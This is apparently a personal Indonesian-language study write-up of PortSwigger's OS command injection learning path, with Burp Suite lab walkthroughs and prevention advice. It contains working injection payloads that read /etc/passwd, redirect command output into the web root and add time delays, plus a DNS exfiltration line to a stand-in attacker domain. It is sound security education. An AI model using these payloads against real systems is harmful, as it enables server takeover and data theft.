# OS Command Injection — PortSwigger Web Security Academy

[🇬🇧 English](os-command-injection-en.md)

﷽

## Apa itu OS command injection?

![OS command injection](images/overview/command-injection.png)

OS command injection disebut juga shell injection. Ini memungkinkan penyerang mengeksekusi perintah sistem operasi (OS) di server yang menjalankan aplikasi, dan biasanya bisa menguasai sepenuhnya aplikasi beserta datanya. Sering kali penyerang bisa memanfaatkan kerentanan OS command injection untuk menguasai bagian lain dari infrastruktur hosting, dan mengeksploitasi trust relationships untuk memindahkan serangan ke sistem lain di organisasi.

## Menyuntikkan command OS

Dalam contoh ini, aplikasi belanja mengizinkan user melihat apakah item ada di stok di toko tertentu. Informasi diakses via URL:

```
https://insecure-website.com/stockStatus?productID=381&storeID=29
```

Untuk menyediakan info stok, aplikasi harus query berbagai legacy systems. Karena alasan historis, fungsionalitasnya diimplementasikan dengan memanggil shell command dengan product dan store IDs sebagai argumen:

```
stockreport.pl 381 29
```

Command ini mengeluarkan stock status untuk item yang ditentukan, yang dikembalikan ke user. Aplikasi tidak mengimplementasikan pertahanan terhadap OS command injection, jadi penyerang bisa submit input berikut untuk eksekusi perintah sembarangan:

```
& echo aiwefwlguh &
```

Kalau input ini di-submit di parameter `productID`, command yang dieksekusi aplikasi adalah:

```
stockreport.pl & echo aiwefwlguh & 29
```

Command `echo` menyebabkan string yang di-supply di-echo di output. Ini cara berguna buat test beberapa tipe OS command injection. Karakter `&` adalah shell command separator. Dalam contoh ini, dia menyebabkan tiga command terpisah dieksekusi, satu setelah lainnya.

Output yang dikembalikan ke user:

```
Error - productID was not provided
aiwefwlguh
29: command not found
```

Tiga baris output menunjukkan bahwa:

- Command `stockreport.pl` asli dieksekusi tanpa argumen yang diharapkan, jadi return error message.
- Command `echo` yang di-inject dieksekusi, dan string yang di-supply di-echo di output.
- Argument asli `29` dieksekusi sebagai command, yang menyebabkan error.

Menempatkan additional command separator `&` setelah injected command berguna karena memisahkan injected command dari apa yang mengikuti injection point. Ini mengurangi kemungkinan bahwa yang mengikuti akan mencegah injected command dari dieksekusi.

### Lab: OS command injection, kasus sederhana

Lab ini berisi kerentanan OS command injection pada fitur pengecekan stok produk. Aplikasi mengeksekusi shell command yang berisi product ID dan store ID buatan pengguna, dan mengembalikan output mentah dari command tersebut di responsnya.

Untuk menyelesaikan lab, jalankan command `whoami` dan ambil output-nya.

<details>
<summary>Detail lab, screenshot & walkthrough 0.1</summary>

**Screenshots:**

![Halaman produk — cek stok](images/lab-0.1-os-command-injection-simple-case/01-product-page-stock-check.png)

![Burp Suite — request/response cek stok normal](images/lab-0.1-os-command-injection-simple-case/02-burp-stock-request-response.png)

![Burp Suite — test karakter pipe syntax error](images/lab-0.1-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)

![Burp Suite — injeksi command baca /etc/passwd](images/lab-0.1-os-command-injection-simple-case/04-command-injection-etc-passwd.png)

![Lab selesai — whoami mengembalikan academy](images/lab-0.1-os-command-injection-simple-case/05-lab-solved.png)

![Overview halaman produk](images/lab-0.1-os-command-injection-simple-case/06-product-page-overview.png)

##### Tutorial

1. Buka halaman produk, klik "Check stock"
2. Intercept di Burp: `POST /product/stock` dengan `productId=2&storeId=1`
3. Test injeksi: `storeId=1|` → syntax error konfirmasi eksekusi shell
4. Injeksi `storeId=1|cat /etc/passwd` → mengembalikan daftar user
5. Untuk solusi: `storeId=1|whoami` → mengembalikan `academy`
6. Submit `academy` untuk menyelesaikan lab

##### Referensi

<details>
<summary>1. Command Injection - Lab #1 OS command injection, simple case — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=GDUadTiXXVk
Tujuan: Di video ini, kita membahas Lab #1 di modul Command Injection Web Security Academy. Lab ini berisi kerentanan OS command injection pada pengecekan stok produk. Aplikasi mengeksekusi shell command yang berisi product dan store IDs buatan user, dan mengembalikan output mentah dari command di responsnya. Untuk menyelesaikan lab, kita eksekusi command whoami untuk menentukan nama user saat ini.

</details>

<details>
<summary>2. OS Command Injection - Simple Case by z3nsh3ll</summary>

Video: https://www.youtube.com/watch?v=fyloiMlGNFI
Tujuan: Di video ini kita jawab pertanyaan 'Apa itu OS Command injection'. Kita juga lihat demonstrasi konsep dengan contoh sederhana di mana web server rentan terhadap tipe eksploit ini.
</details>

<details>
<summary>3. OS Command Injection, simple case — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=clUDnn66BR8
Tujuan: Video ini menampilkan solusi lab "OS command injection, simple case" dari Web Security Academy (Portswigger)

</details>

</details>

## Command yang berguna

Setelah kamu mengidentifikasi kerentanan OS command injection, berguna untuk mengeksekusi beberapa command awal untuk mendapatkan informasi tentang sistem. Berikut ringkasan beberapa command yang berguna di platform Linux dan Windows:

| Tujuan command | Linux | Windows |
|---|---|---|
| Nama user saat ini | `whoami` | `whoami` |
| Sistem operasi | `uname -a` | `ver` |
| Konfigurasi jaringan | `ifconfig` | `ipconfig /all` |
| Koneksi jaringan | `netstat -an` | `netstat -an` |
| Proses yang berjalan | `ps -ef` | `tasklist` |

## Kerentanan blind OS command injection

Banyak instance OS command injection adalah kerentanan blind. Artinya aplikasi tidak mengembalikan output dari command di dalam HTTP response-nya. Kerentanan blind tetap bisa dieksploitasi, tapi butuh teknik yang berbeda.

Sebagai contoh, bayangkan website yang mengizinkan user submit feedback tentang situs. User memasukkan email dan pesan feedback. Aplikasi server-side lalu generate email ke admin situs berisi feedback. Untuk melakukan ini, dia memanggil program `mail` dengan detail yang di-submit:

```
mail -s "This site is great" -aFrom:peter@normal-user.net feedback@vulnerable-website.com
```

Output dari command `mail` (kalau ada) tidak dikembalikan di response aplikasi, jadi payload `echo` tidak akan kerja. Di situasi ini, kamu bisa pakai berbagai teknik lain untuk deteksi dan eksploitasi kerentanan.

### Mendeteksi blind OS command injection menggunakan time delay

Kamu bisa pakai command yang di-inject untuk memicu time delay, sehingga kamu bisa konfirmasi command dieksekusi berdasarkan waktu yang dibutuhkan aplikasi untuk respond. Command `ping` cara bagus buat ini, karena memungkinkan spesifik jumlah paket ICMP yang dikirim. Ini memungkinkan kontrol waktu yang dibutuhkan command untuk jalan:

```
& ping -c 10 127.0.0.1 &
```

Command ini menyebabkan aplikasi ping network adapter loopback-nya selama 10 detik.

### Lab: Blind OS command injection dengan time delay

Lab ini berisi kerentanan blind OS command injection pada fungsi feedback.

Aplikasi mengeksekusi shell command yang berisi detail buatan pengguna. Output dari command tidak dikembalikan di response.

<details>
<summary>Detail lab, screenshot & walkthrough 0.2</summary>

Untuk menyelesaikan lab, eksploitasi kerentanan blind OS command injection untuk menyebabkan delay 10 detik.

**Screenshots:**

![Halaman feedback](images/lab-0.2-blind-time-delays/01-feedback-page.png)

![Burp Suite — submit feedback normal](images/lab-0.2-blind-time-delays/02-burp-normal-feedback-submit.png)

![Burp Suite — test injeksi sleep 10](images/lab-0.2-blind-time-delays/03-test-injection-sleep-10.png)

![Burp Suite — test injeksi sleep 10 spasi](images/lab-0.2-blind-time-delays/04-test-injection-sleep-10-spaced.png)

![Burp Suite — response delay 10 detik](images/lab-0.2-blind-time-delays/05-response-10-sec-delay.png)

![Lab selesai](images/lab-0.2-blind-time-delays/06-lab-solved.png)

##### Tutorial

1. Buka halaman feedback, isi form, submit normal
2. Intercept di Burp: `POST /feedback/submit` dengan `email=iMoon07@portswigger.com`
3. Test injeksi: `email=iMoon07@portswigger.com||sleep 10||` — response butuh ~10 detik
4. Konfirmasi dengan payload spasi: `email=iMoon07@portswigger.com|| sleep 10 ||` — delay 10 detik sama
5. Burp menampilkan "Done 114 bytes | 10.195 millis" konfirmasi blind RCE via time delay
6. Lab selesai

##### Referensi

<details>
<summary>4. Command Injection - Lab #2 Blind OS command injection with time delays — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=YHQXfPWo1vI
Tujuan: Di video ini, kita membahas Lab #2 di modul Command Injection Web Security Academy. Lab ini berisi kerentanan blind OS command injection pada fungsi feedback. Aplikasi mengeksekusi shell command yang berisi detail buatan user. Output dari command tidak dikembalikan di response. Untuk menyelesaikan lab, kita eksploitasi kerentanan blind OS command injection untuk menyebabkan delay 10 detik.

</details>

<details>
<summary>5. Blind OS Command Injection, with time delays — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=clUDnn66BR8
Tujuan: Video ini menampilkan solusi lab "Blind OS command injection with time delays" dari Web Security Academy (Portswigger)

</details>

</details>

### Mengeksploitasi blind OS command injection dengan redirect output

Kamu bisa redirect output dari command yang di-inject ke file di dalam web root yang kemudian bisa diambil pakai browser. Contohnya, kalau aplikasi serve static resources dari filesystem location `/var/www/static`, kamu bisa submit input berikut:

```
& whoami > /var/www/static/whoami.txt &
```

Karakter `>` mengirim output dari command `whoami` ke file yang ditentukan. Kamu lalu bisa pakai browser untuk fetch `https://vulnerable-website.com/whoami.txt` untuk ambil file, dan lihat output dari injected command.

### Lab: Blind OS command injection dengan redirect output

Lab ini berisi kerentanan blind OS command injection pada fungsi feedback.

Aplikasi mengeksekusi shell command yang berisi detail buatan pengguna. Output dari command tidak dikembalikan di response. Tapi, kamu bisa pakai output redirection untuk capture output dari command. Ada folder writable di:

```
/var/www/images/
```

<details>
<summary>Detail lab, screenshot & walkthrough 0.3</summary>

Aplikasi menyajikan gambar katalog produk dari lokasi ini. Kamu bisa redirect output dari command yang di-inject ke file di folder ini, lalu ambil isinya lewat URL load gambar.

Untuk menyelesaikan lab, jalankan command `whoami` dan ambil output-nya.

**Screenshots:**

![Halaman feedback](images/lab-0.3-blind-output-redirection/01-feedback-page.png)

![Burp Suite — submit feedback normal](images/lab-0.3-blind-output-redirection/02-burp-normal-feedback-submit.png)

![Burp Suite — test injeksi sleep 10](images/lab-0.3-blind-output-redirection/03-test-injection-sleep-10.png)

![Burp Suite — test injeksi sleep 10 v2](images/lab-0.3-blind-output-redirection/04-test-injection-sleep-10-v2.png)

![Burp Suite — response delay 10 detik](images/lab-0.3-blind-output-redirection/05-response-10-sec-delay.png)

![Burp Suite — GET gambar existing 21.jpg cari path](images/lab-0.3-blind-output-redirection/06-injection-whoami-redirect.png)

![Burp Suite — injeksi whoami redirect ke imoon07.txt](images/lab-0.3-blind-output-redirection/07-get-redirected-output-whoami.png)

![Browser — GET imoon07.txt mengembalikan output whoami](images/lab-0.3-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)

![Burp Suite — injeksi cat /etc/passwd redirect ke imoon07.txt](images/lab-0.3-blind-output-redirection/09-get-redirected-etc-passwd.png)

![Browser — GET imoon07.txt mengembalikan passwd lengkap](images/lab-0.3-blind-output-redirection/10-lab-solved.png)

![Burp Suite — detail request whoami](images/lab-0.3-blind-output-redirection/11-burp-whoami-request.png)

![Burp Suite — detail request cat /etc/passwd](images/lab-0.3-blind-output-redirection/12-burp-cat-etc-passwd-request.png)

![Konfirmasi lab selesai](images/lab-0.3-blind-output-redirection/13-lab-solved-confirmation.png)

##### Tutorial

1. Buka halaman feedback, submit normal — intercept di Burp: `POST /feedback/submit`
2. Konfirmasi blind RCE dengan time delay: `email=test@test.com||sleep 10||` — delay 10.232 detik
3. Cari path writable: pakai Repeater GET `/image?filename=21.jpg` — konfirmasi `/var/www/images/` akses lewat endpoint gambar
4. Injeksi whoami output redirection: `email=test@portswigger.com||whoami>/var/www/images/imoon07.txt||`
5. Ambil output: `GET /image?filename=imoon07.txt` → mengembalikan `peter-rSjPiz`
6. Injeksi cat /etc/passwd redirection: `email=test@portswigger.com||cat /etc/passwd>/var/www/images/imoon07.txt||`
7. Ambil: `GET /image?filename=imoon07.txt` → output lengkap `/etc/passwd`
8. Submit `peter-rSjPiz` sebagai jawaban untuk menyelesaikan lab

##### Referensi

<details>
<summary>6. Command Injection - Lab #3 Blind OS command injection with output redirection — Rana Khalil </summary>

Video: https://www.youtube.com/watch?v=4Wl9Ap8cmqQ
Tujuan: Di video ini, kita membahas Lab #3 di modul Command Injection Web Security Academy. Lab ini berisi kerentanan blind OS command injection pada fungsi feedback. Aplikasi mengeksekusi shell command yang berisi detail buatan user. Output dari command tidak dikembalikan di response. Tapi, kamu bisa pakai output redirection untuk capture output dari command. Ada folder writable di: /var/www/images/.

</details>

<details>
<summary>7. Blind OS Command Injection, with output redirection — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=Cocf02tBZak
Tujuan: Video ini menampilkan solusi lab "Blind OS command injection with output redirection" dari Web Security Academy (Portswigger)

</details>

</details>

### Mengeksploitasi blind OS command injection menggunakan teknik out-of-band (OAST)

Kamu bisa pakai command yang di-inject yang akan memicu interaksi jaringan out-of-band dengan sistem yang kamu kendalikan, pakai teknik OAST. Contohnya:

```
& nslookup kgji2ohoyw.web-attacker.com &
```

Payload ini pakai command `nslookup` untuk menyebabkan DNS lookup untuk domain yang ditentukan. Penyerang bisa monitor apakah lookup terjadi, untuk konfirmasi apakah command berhasil di-inject.

### Lab: Blind OS command injection dengan interaksi out-of-band

<details>
<summary>Detail lab, screenshot & walkthrough 0.4</summary>

Lab ini berisi kerentanan blind OS command injection pada fungsi feedback.

Aplikasi mengeksekusi shell command yang berisi detail buatan pengguna. Command dieksekusi secara asynchronous dan tidak berpengaruh pada respons aplikasi. Tidak memungkinkan untuk redirect output ke lokasi yang bisa kamu akses. Namun, kamu bisa memicu interaksi out-of-band dengan domain eksternal.

Untuk menyelesaikan lab, eksploitasi kerentanan blind OS command injection untuk mengeluarkan DNS lookup ke Burp Collaborator.

> Catatan: Untuk mencegah platform Academy dipakai menyerang pihak ketiga, firewall kami memblokir interaksi antara lab dan sistem eksternal sembarang. Untuk menyelesaikan lab, kamu harus memakai server public default Burp Collaborator.

##### Tutorial

1. Lab ini butuh **Burp Collaborator** (Burp Suite Professional).
2. **Tidak dikerjakan** — dilewati karena butuh server public default Burp Collaborator.

##### Referensi

<details>
<summary>4. Command Injection - Lab #4 Blind OS command injection with out-of-band interaction — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=GUT03VBj7Vc
Tujuan: Lab ini berisi kerentanan blind OS command injection pada fungsi feedback. Untuk menyelesaikan lab, eksploitasi kerentanan untuk mengeluarkan DNS lookup ke Burp Collaborator.
</details>

<details>
<summary>Blind OS command injection with out-of-band interaction — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=ocqIy3zsZgo
Tujuan: Solusi video "Blind OS command injection with out-of-band interaction".
</details>

</details>

### Mengeksploitasi blind OS command injection menggunakan teknik out-of-band (OAST) - Lanjutan 

Channel out-of-band menyediakan cara mudah untuk eksfiltrasi output dari injected commands:

```
& nslookup `whoami`.kgji2ohoyw.web-attacker.com &
```

Ini menyebabkan DNS lookup ke domain penyerang yang berisi hasil command `whoami`:

```
wwwuser.kgji2ohoyw.web-attacker.com
```

### Lab: Blind OS command injection dengan eksfiltrasi data out-of-band

<details>
<summary>Detail lab, screenshot & walkthrough 0.5</summary>

Lab ini berisi kerentanan blind OS command injection pada fungsi feedback.

Aplikasi mengeksekusi shell command yang berisi detail buatan pengguna. Command dieksekusi secara asynchronous dan tidak berpengaruh pada respons aplikasi. Tidak memungkinkan untuk redirect output ke lokasi yang bisa kamu akses. Namun, kamu bisa memicu interaksi out-of-band dengan domain eksternal.

Untuk menyelesaikan lab, jalankan command `whoami` dan eksfiltrasi output-nya via DNS query ke Burp Collaborator. Kamu perlu memasukkan nama user saat ini untuk menyelesaikan lab.

> Catatan: Untuk mencegah platform Academy dipakai menyerang pihak ketiga, firewall kami memblokir interaksi antara lab dan sistem eksternal sembarang. Untuk menyelesaikan lab, kamu harus memakai server public default Burp Collaborator.

##### Tutorial

1. Lab ini butuh **Burp Collaborator** (Burp Suite Professional).
2. **Tidak dikerjakan** — dilewati karena butuh server public default Burp Collaborator.

##### Referensi

<details>
<summary>5. Command Injection - Lab #5 Blind OS command injection with out-of-band data exfiltration — Rana Khalil</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=oAYwt19DlGw
Tujuan: Lab ini berisi kerentanan blind OS command injection. Untuk menyelesaikan lab, jalankan `whoami` dan eksfiltrasi output via DNS query ke Burp Collaborator.
</details>

<details>
<summary>Blind OS command injection with out-of-band data exfiltration — Michael Sommer</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=SliqOK3RgEA
Tujuan: Solusi video "Blind OS command injection with out-of-band data exfiltration".
</details>

</details>

## Cara menyuntikkan command OS

Kamu bisa pakai sejumlah shell metacharacters untuk melakukan serangan OS command injection. Sejumlah karakter berfungsi sebagai command separator, memungkinkan command di-chain bersama. Command separator berikut kerja di Windows dan Unix-based systems:

- `&`
- `&&`
- `|`
- `||`

Command separator berikut hanya kerja di Unix-based systems:

- `;`
- Newline (`0x0a` atau `\n`)

Di Unix-based systems, kamu juga bisa pakai backticks atau karakter dollar untuk jalankan inline execution injected command di dalam command asli:

- `` injected command ``
- `$(injected command)`

Shell metacharacters yang berbeda punya perilaku yang sedikit beda yang mungkin mengubah apakah mereka kerja di situasi tertentu. Ini bisa mempengaruhi apakah mereka allow in-band retrieval command output atau berguna hanya untuk blind exploitation.

Kadang, input yang kamu kontrol muncul dalam tanda kutip di command asli. Di situasi ini, kamu perlu akhiri quoted context (pakai `"` atau `'`) sebelum pakai shell metacharacters yang cocok untuk inject command baru.

## Cara mencegah serangan OS command injection

Cara paling efektif mencegah kerentanan OS command injection adalah jangan pernah panggil OS commands dari application-layer code. Hampir di semua kasus, ada cara berbeda untuk implement fungsionalitas yang dibutuhkan pakai platform APIs yang lebih aman.

Kalau kamu harus panggil OS commands dengan user-supplied input, kamu harus lakukan strong input validation. Contoh validasi efektif:

- Validasi against whitelist nilai yang diperbolehkan.
- Validasi bahwa input adalah angka.
- Validasi bahwa input hanya berisi alphanumeric, tidak syntax atau whitespace lain.

Jangan pernah coba sanitize input dengan escaping shell metacharacters. Di praktiknya, ini terlalu error-prone dan rentan dibypass oleh penyerang yang skilled.

## Selamat! Kamu telah menyelesaikan OS Command Injection.

**OS Command Injection**

Learning path ini mencakup OS command injection — dari menyuntikkan shell metacharacter & command yang berguna sampai deteksi blind via time delay, redirect output, dan teknik out-of-band (OAST) — plus cara mencegahnya.

[PortSwigger – OS Command Injection Learning Path](https://portswigger.net/web-security/os-command-injection)

**Status:** Selesai ✓